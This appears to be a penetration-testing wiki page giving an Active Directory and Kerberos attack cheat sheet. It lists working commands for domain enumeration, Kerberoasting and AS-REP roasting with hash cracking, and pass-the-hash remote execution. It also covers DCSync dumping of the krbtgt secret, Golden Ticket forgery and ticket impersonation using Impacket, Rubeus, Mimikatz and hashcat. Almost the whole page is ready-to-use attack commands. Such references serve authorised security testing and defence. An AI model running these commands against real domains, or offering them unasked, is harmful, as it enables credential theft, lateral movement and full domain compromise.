---
title: Active Directory
description: >-
  Active Directory and Kerberos commands for mapping domains, assessing ticket
  abuse, and validating common lateral-movement paths.
icon: spray-can
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Active Directory

## Active Directory & Kerberos — Cheat Sheet

{% hint style="info" %}
**What is Active Directory?**

Active Directory is Microsoft's identity and policy platform for Windows domains. Its Kerberos tickets, directory permissions, and trust relationships create paths that can be mapped and assessed from a domain foothold.
{% endhint %}

Replace `domain.com`, example identities, `192.0.2.20`, and uppercase hash or ticket values with the matching domain data. Impacket examples assume the named scripts are available locally; Rubeus and Mimikatz commands run from their executable directory. LDAP anonymous searches can be denied, and AD PowerShell cmdlets require the ActiveDirectory module. Replication, ticket impersonation, and remote execution each require the relevant account permissions and target configuration.

<details open>

<summary>Domain Enumeration</summary>

{% code title="List domain user accounts" overflow="wrap" %}
```powershell
net user /domain
```
{% endcode %}

{% code title="Inspect Domain Admins membership" overflow="wrap" %}
```powershell
net group "Domain Admins" /domain
```
{% endcode %}

{% code title="Identify domain controllers" overflow="wrap" %}
```powershell
nltest /dclist:domain.com
```
{% endcode %}

{% code title="Enumerate users with Active Directory PowerShell" overflow="wrap" %}
```powershell
Get-ADUser -Filter * -Properties * | Select Name,SamAccountName,Enabled
```
{% endcode %}

{% code title="Retrieve Domain Admins with PowerShell" overflow="wrap" %}
```powershell
Get-ADGroupMember "Domain Admins" | Select Name,SamAccountName
```
{% endcode %}

{% code title="Query user objects over LDAP" overflow="wrap" %}
```bash
ldapsearch -H ldap://192.0.2.20 -x -b "dc=domain,dc=com" "(objectClass=user)" sAMAccountName
```
{% endcode %}

{% code title="Collect BloodHound relationship data" overflow="wrap" %}
```bash
bloodhound-python -u user -p pass -d domain.com -c All --zip
```
{% endcode %}

</details>

<details open>

<summary>Kerberoasting</summary>

{% code title="Request service-ticket hashes with Impacket" overflow="wrap" %}
```bash
python3 GetUserSPNs.py domain.com/user:password -dc-ip 192.0.2.20 -request
```
{% endcode %}

{% code title="Export Kerberos service-ticket hashes" overflow="wrap" %}
```powershell
.\Rubeus.exe kerberoast /outfile:hashes.txt
```
{% endcode %}

{% code title="Crack Kerberos TGS hashes" overflow="wrap" %}
```bash
hashcat -m 13100 -a 0 hashes.txt rockyou.txt
```
{% endcode %}

</details>

<details open>

<summary>AS-REP Roasting</summary>

{% code title="Request AS-REP material without credentials" overflow="wrap" %}
```bash
python3 GetNPUsers.py domain.com/ -dc-ip 192.0.2.20 -usersfile users.txt -no-pass
```
{% endcode %}

{% code title="Export accounts without pre-authentication" overflow="wrap" %}
```powershell
.\Rubeus.exe asreproast /outfile:asrep_hashes.txt
```
{% endcode %}

{% code title="Crack AS-REP hashes" overflow="wrap" %}
```bash
hashcat -m 18200 -a 0 asrep_hashes.txt rockyou.txt
```
{% endcode %}

</details>

<details open>

<summary>Pass-the-Hash</summary>

{% code title="Authenticate over SMB with Impacket PsExec" overflow="wrap" %}
```bash
python3 psexec.py -hashes :NTLM_HASH domain/user@target
```
{% endcode %}

{% code title="Validate an NTLM hash over SMB" overflow="wrap" %}
```bash
crackmapexec smb target -u user -H NTLM_HASH
```
{% endcode %}

{% code title="Execute through WMI using an NTLM hash" overflow="wrap" %}
```bash
python3 wmiexec.py -hashes :NTLM_HASH domain/user@target
```
{% endcode %}

</details>

<details open>

<summary>Directory Replication</summary>

{% code title="Retrieve domain credential material with Impacket" overflow="wrap" %}
```bash
python3 secretsdump.py domain/user:pass@192.0.2.20
```
{% endcode %}

{% code title="Request the KRBTGT account through DCSync" overflow="wrap" %}
```powershell
.\mimikatz.exe "lsadump::dcsync /domain:domain.com /user:krbtgt" "exit"
```
{% endcode %}

</details>

<details open>

<summary>Kerberos Ticket Operations</summary>

{% code title="Create and inject a Golden Ticket" overflow="wrap" %}
```powershell
.\mimikatz.exe "kerberos::golden /user:Administrator /domain:domain.com /sid:DOMAIN_SID /krbtgt:KRBTGT_NTLM_HASH /ptt" "exit"
```
{% endcode %}

{% code title="Load an existing Kerberos ticket" overflow="wrap" %}
```powershell
.\mimikatz.exe "kerberos::ptt ticket.kirbi" "exit"
```
{% endcode %}

{% code title="Inject a base64-encoded ticket with Rubeus" overflow="wrap" %}
```powershell
.\Rubeus.exe ptt /ticket:BASE64_TICKET
```
{% endcode %}

{% code title="Request a service ticket while impersonating a user" overflow="wrap" %}
```bash
python3 getST.py -spn cifs/server.domain.com -impersonate Administrator domain.com/user:pass
```
{% endcode %}

</details>
